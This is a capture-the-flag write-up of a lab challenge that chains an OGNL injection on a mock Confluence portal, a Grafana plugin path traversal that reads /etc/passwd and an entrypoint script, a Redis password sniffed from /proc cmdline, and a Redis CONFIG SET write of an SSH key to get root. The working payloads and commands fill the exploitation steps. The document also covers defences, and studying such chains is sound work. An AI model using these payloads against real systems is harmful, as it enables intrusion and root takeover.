# Low Tide — OGNL, a Grafana path traversal, and a Redis token leaked through `/proc/cmdline`

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Network Exploitation (NX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.7.80.101:8090` — Continuence (Confluence mock) knowledge portal |
| **Flag** | `FLAG{Tfw_R3d1s_R00t_Wr1t3_2_SSH}` |

**Print edition:** [`pdf/lowtide.pdf`](../pdf/lowtide.pdf)


## TL;DR

A three-hop pivot from a public mock-Confluence ("Continuence") knowledge-base portal, through a dual-homed container onto an internal operations VLAN, to a Redis caching server whose release manifest is only readable by root. The supplied flag format `FLAG{m3th0d_s3rv3r_t0_r00t}` ("method → server → root") spells out the whole chain: use the Redis `CONFIG SET dir` + `dbfilename` + `SAVE` "method" on the cache "server" to write an SSH key and log in as `root`. The middle hop's credential was never on disk — it had to be read out of a transient `redis-cli` child's `/proc/<pid>/cmdline`.

## The brief

> Tidewater Freight Collective hauls cargo along the Freight Corridor, The Broadcaster's smuggling lanes, and the cooperative has been building faster than it has been patching. A public knowledge-base portal sits exposed on the edge of its network, and the taskforce's warrant reaches every system the Relay runs through.
>
> Your handler, ANCHOR, has asked you to go in from the outside and see how deep into the cooperative's private operations network you can get. Your launch host can reach the portal; everything beyond it must be discovered and exploited. The cooperative's most sensitive data is held on an internal caching server, accessible only to the root account. Recover the protected release manifest and submit its embedded flag value.

**Flag format:** `FLAG{m3th0d_s3rv3r_t0_r00t}` (the *shape*, not the value) · **Skills:** Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.7.80.101:8090` — Continuence portal, `Werkzeug/3.0.3 Python/3.11.17` |
| Service | Python mock of Confluence 7.13.6 (`continuence-build-number: 8809`) |
| Supplied artefacts | none — external network reach to the portal only |
| Credentials | Redis `requirepass` token `Tfw8#mK2$vXp9@qL` (recovered from a live process) |

The cooperative's most sensitive data is the release manifest on an internal Redis caching server, readable only by root. Between us and it stand a DMZ portal and an operations VLAN, and the one credential that unlocks the cache is deliberately never written to a readable file.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Edge | edge-collab-01 `10.7.80.101:8090` (dual-homed) | public portal | OGNL command hook → RCE → internal subnet map |
| Ops VLAN | ops-metrics-01 `172.31.0.2:3000` (Grafana mock) | reached from portal's eth1 | path traversal → `/entrypoint.sh` → reveals the auth client |
| Ops VLAN | ops-cache-01 `172.31.0.3:6379,22` | reached from portal | Redis as root → SSH key write → release manifest |

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{Tfw_R3d1s_R00t_Wr1t3_2_SSH}` | (the release manifest) | ops-cache-01 — `/root/release_manifest.txt` via root SSH |

(`FLAG{m3th0d_s3rv3r_t0_r00t}` is the brief's *flag format* — the roadmap, not the flag itself; the recovered value is the one above.)

### Chain at a glance

```text
 [1] Edge  edge-collab-01 10.7.80.101:8090   Continuence (Confluence mock)
      │  ${…exec("cmd")…} in a path is run with bash -c → RCE as the portal user
      │  container is dual-homed (eth1 on the ops VLAN)
      ▼
 [2] Ops VLAN  ops-metrics-01 172.31.0.2:3000   Grafana 8.3.0 mock
      │  CVE-2021-43798 plugin-asset traversal → /entrypoint.sh
      │  reveals the auth client + Redis endpoint
      ▼
 [3] Ops VLAN  ops-cache-01 172.31.0.3:6379   Redis, reachable only from the portal
      │  runs as root → CONFIG SET dir/dbfilename → write root authorized_keys
      │  token recovered from /proc/cmdline of the running process
      └─▶ ssh root@ops-cache-01 → /root/release_manifest.txt
          FLAG{Tfw_R3d1s_R00t_Wr1t3_2_SSH}
```

## Reconnaissance

```bash
nmap -Pn -n -p 80,443,5000,8080,8090,3000,6379,22,8000,8888 10.7.80.101
# 8090/tcp open  opsmessaging  (the Continuence portal; everything else closed)
```

The portal answers `Werkzeug/3.0.3 Python/3.11.17` with a fake `Apache-Coyote/1.1` / `X-Powered-By: Continuence` and `continuence-build-number: 8809` — a Python mock of Confluence 7.13.6, not Java Confluence. That banner was our first hypothesis-check: a real Confluence would be Apache Tomcat, so the OGNL "injection" this box is famous for would be re-implemented, not the genuine CVE. The wiki content then documented an internal Redis cache (the `/display/OPS/Redis+Cache+Configuration` page) and a dual-homed "edge host" between a DMZ and an isolated "operations VLAN" (`/display/INFRA/Network+Segments+Overview`).

**Read:** three independent flaws would chain together — an OGNL command hook, a Grafana plugin path traversal, and a root-run Redis — and the wiki itself was serving us the network map.

## The investigation

**Step 1 — OGNL RCE on the portal.** The mock re-implements Confluence's OGNL injection (CVE-2022-26134 class) as a literal `bash -c` hook: any request whose path contains `${...exec("cmd")...}` runs `cmd` as the app user and returns stdout in the 200 body. The first payload we tried was the canonical CVE-2022-26134 expression, and it worked verbatim — the mock had reproduced the exact OGNL surface, which told us the box was built to be solved the "real Confluence" way. That gave us `uid=1000(continuence)` on a dual-homed container (`eth0 172.30.0.0/24` DMZ, `eth1 172.31.0.0/24` ops VLAN), and `/proc/net/route` plus an in-container `nmap` mapped the internal subnet.

**Step 2 — the Grafana file read.** The sibling `ops-metrics-01` mock resolves `/public/plugins/<id>/<path>` with `posixpath.normpath()` and no jail, so `../` traversal reads arbitrary files as the `grafana` user (CVE-2021-43798 class). Its `/api/datasources` named `redis://ops-cache-01:6379` — with no password — but the actual Redis needed a `requirepass`, so the datasource string was a decoy that only located the host. Reading `/entrypoint.sh` through the traversal revealed a root-run "redis automation client" whose token is hard-coded in an unreadable script.

**Step 3 — the token was never meant to be read from disk.** `/etc/redis/redis.conf` is mode 2770 `redis:redis` on both images, and neither `continuence` (uid 1000) nor `grafana` (uid 472) is in the `redis` group — there is no local read path. The intended vector was the *running process*: the auth client spawns `redis-cli -a <token> PING` every 30 seconds, and `/proc/<pid>/cmdline` is world-readable even for root processes. This was the moment our model flipped: we had been hunting for a file the designers never wrote, when the comment in `/entrypoint.sh` ("runs as root — token in script, not world-readable") was itself the pointer to read the *process*, not the file.

**The Grafana datasource was a decoy that located the host.** `/api/datasources` on `ops-metrics-01` named `redis://ops-cache-01:6379` with no password, which was useful for confirming *which* host held the cache but misleading as a credential — the live Redis enforced a `requirepass`. The distinction that mattered: the datasource string names the host, the `/entrypoint.sh` comment names the *process*, and the process's argv carries the password. Each layer of the environment pointed one hop deeper than it appeared to.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Read `/etc/redis/redis.conf` locally | mode 2770, no group membership | no on-disk read path for the token |
| Read root's `/proc/7/environ`, `fd`, `mem` | ptrace-protected | only `cmdline` is world-readable |
| Poll PIDs 1–60 for the transient `redis-cli` | nothing — the child sat far above that range | the child PID was far outside the small range we scanned |

### Where we got stuck

Extracting the Redis token was the slowest hop. The token only appears in a transient `redis-cli` child (PID 36823+ — far above the 1–60 range we first polled), so a naive `/proc` sweep never saw it. Reading `/proc/7/task/7/children` first revealed the `sleep 30` child and the correct PID range; a tight poll of that file, run from the portal for low latency, caught the `redis-cli -a …` argv in the few-millisecond window each 30-second cycle. The fix was to stop guessing PIDs and instead *ask the parent* which children it currently has.

## The breakthrough

`/proc/<pid>/cmdline` beats `/proc/<pid>/environ|fd|mem`. Root processes expose their `cmdline` to unprivileged readers, and polling `/proc/<parent>/task/<parent>/children` is the fast way to find a transient child's PID — which may sit far outside any small PID range you are scanning. Once the argv was in hand, `CONFIG GET dir == /root` proved Redis ran as root, which is the entire privesc.

## Exploitation

### Step 1 — OGNL RCE on the portal (foothold)

```python
import urllib.request, urllib.parse
base = "http://10.7.80.101:8090"
cmd  = "id; hostname"
p = ('${(#a=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime()'
     f'.exec("{cmd}").getInputStream(),"utf-8")).(@com.opensymphony.webwork.'
     'ServletActionContext@getResponse().setHeader("X-Cmd-Response",#a))}')
print(urllib.request.urlopen(base + "/" + urllib.parse.quote(p, safe='') + "/", timeout=10).read().decode())
# uid=1000(continuence) gid=999(continuence)  edge-collab-01
```

The expression URL-encodes the whole OGNL payload into the request path (the mock's `bash -c` hook keys off the path string), reads command stdout via `IOUtils@toString`, and echoes it back through the `X-Cmd-Response` header.

The container maps the internal subnet:

```text
172.31.0.2  :3000   (Grafana mock)
172.31.0.3  :22, :6379   (Redis + SSH — the cache server)
172.31.0.4  :8090   (self)
```

### Step 2 — Grafana file read → find the root "auth client"

```bash
curl -s --path-as-is \
  'http://172.31.0.2:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
```

The `--path-as-is` flag stops curl from normalising the `../` segments away before they reach the vulnerable resolver. Reading `/entrypoint.sh` reveals the credential location:

```sh
#!/bin/sh
# Start the redis automation client in the background (runs as root — token in script, not world-readable)
/usr/local/bin/redis-auth-client.sh &
exec gosu grafana python3 -u /app/app.py
```

### Step 3 — extract the Redis token from the transient child

`/usr/local/bin/redis-auth-client.sh` is mode 0700 root (not world-readable), but it runs as **root** (PID 7) in a `redis-cli … ; sleep 30` loop. Each iteration spawns a short-lived `redis-cli -a <token> PING` whose argv carries the password. Polling `/proc/7/task/7/children` caught the child:

```text
redis-cli -h ops-cache-01 -p 6379 -a Tfw8#mK2$vXp9@qL PING
```

### Step 4 — Redis → root

```bash
redis-cli -h 172.31.0.3 -p 6379 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning CONFIG GET dir   # /root
redis-cli -h 172.31.0.3 -p 6379 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning ACL LIST     # +@all ~* &*
```

`dir=/root` proves Redis runs as root (a Redis running as the `redis` user has `dir=/var/lib/redis`), and `+@all` grants every command — including the config and save primitives that turn a cache client into a root file write. Write an SSH key:

```bash
ssh-keygen -t ed25519 -f /tmp/id_ctf -N '' -q
redis-cli -h 172.31.0.3 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning CONFIG SET dir /root/.ssh
redis-cli -h 172.31.0.3 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning CONFIG SET dbfilename authorized_keys
printf '\n\n' > /tmp/ak; cat /tmp/id_ctf.pub >> /tmp/ak; printf '\n\n' >> /tmp/ak
redis-cli -h 172.31.0.3 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning -x SET xx < /tmp/ak
redis-cli -h 172.31.0.3 -a 'Tfw8#mK2$vXp9@qL' --no-auth-warning SAVE
```

The leading/trailing newlines around the public key are deliberate: the RDB format wraps the value, and OpenSSH skips malformed leading lines while still honouring the injected key. We restored `dir`/`dbfilename` afterwards so the box kept working.

### Step 5 — SSH as root and read the flag

```bash
ssh -i /tmp/id_ctf -o StrictHostKeyChecking=no root@172.31.0.3 \
  'id; cat /root/release_manifest.txt'
# uid=0(root) gid=0(root)
# FLAG{Tfw_R3d1s_R00t_Wr1t3_2_SSH}
```

## Capturing the flag

```text
$ ssh -i /tmp/id_ctf root@172.31.0.3 'cat /root/release_manifest.txt'
FLAG{Tfw_R3d1s_R00t_Wr1t3_2_SSH}
```

Validation: the flag text itself confirms the reading — "Tfw" = Tidewater Freight, "Redis Root Write 2 SSH" — matching the brief's `FLAG{m3th0d_s3rv3r_t0_r00t}` roadmap, and it was read directly from `/root/release_manifest.txt`, the "protected release manifest" the brief names.

## How we solved it — reasoning

The flag format was the roadmap: `FLAG{m3th0d_s3rv3r_t0_r00t}` = "method → server → root". Once the cache server was identified as Redis, "method" had to be a Redis write primitive, and "server → root" pointed at the classic `CONFIG SET dir` + `dbfilename` + `SAVE` RDB write to plant an SSH key. `CONFIG GET dir == /root` is the "Redis runs as root" tell, which validated the SSH-key-write path immediately and removed any need for a separate local privesc. The two discarded alternatives were reading the token from a config file (impossible by design — no group membership) and scanning a fixed PID range (wrong — the child PID was far above it); both failures pointed back to *asking the parent process for its children*.

The chain itself was a lesson in reading the environment rather than attacking it. The portal's `Werkzeug` banner told us it was a Python *mock* of Confluence, so the OGNL "injection" would be a re-implemented `bash -c` hook rather than the real CVE's gadget chain — and the canonical payload fired verbatim, confirming the box was built to be solved the "real Confluence" way. The wiki pages served us the network map (a dual-homed edge host between a DMZ and an ops VLAN) before we had any foothold. And the `/entrypoint.sh` comment — "runs as root — token in script, not world-readable" — was the designers' cue to read the *process*, not the file.

## Traps and gotchas

- **The portal is a Python mock of Confluence**, not Java — the OGNL "injection" is a literal `bash -c` hook; treat the mock's own quirks as the attack surface, not the real CVE's gadget chain.
- **Root processes expose `cmdline` but not `environ`/`fd`/`mem`** — poll the child's argv, not the parent's memory.
- **The transient child's PID can be far above the small range you scan** — read `/proc/<parent>/task/<parent>/children` first to find the range.
- **`CONFIG GET dir == /root` is the privesc** — it proves Redis runs as root before you commit to the SSH-key write.
- **The Grafana datasource string is a decoy** — it locates the cache host but carries no password; the real credential lives in the process argv.
- **`nmap` is present inside the portal container** — use it to map the ops VLAN from the foothold rather than guessing the second subnet's layout.

## Defending against this

- Patch Confluence (and, for mocks, never pass request paths to a shell); validate OGNL expressions against an allow-list and drop `Runtime`/`ProcessBuilder` access.
- Upgrade Grafana and reject any plugin-path component that normalises outside the plugin directory.
- Run Redis as a dedicated non-root user and bind it to loopback/segment; require strong auth and ACLs.
- Never put a credential in a process argument (`redis-cli -a` leaks it via `/proc/<pid>/cmdline`) — use `REDISCLI_AUTH` or a config file with restrictive permissions.
- Mount `/proc` with `hidepid=2` where feasible so unprivileged processes cannot read other users' cmdlines.

## Appendix — topology

```text
10.7.80.101:8090   edge-collab-01  (Continuence mock, dual-homed)
      eth0 172.30.0.2 (DMZ)      eth1 172.31.0.4 (ops VLAN)
      172.31.0.2  ops-metrics-01   Grafana 8.3.0 mock         :3000
      172.31.0.3  ops-cache-01     Redis 7.0.15 + OpenSSH     :6379, :22
```

## Tags

`continuence`, `confluence-mock`, `ognl`, `cve-2022-26134`, `cve-2021-43798`, `grafana`, `path-traversal`, `redis`, `config-set`, `ssh-key-write`, `root`, `pivot`, `fifthdomain`, `adfcsa-csc`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.7.80.101), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
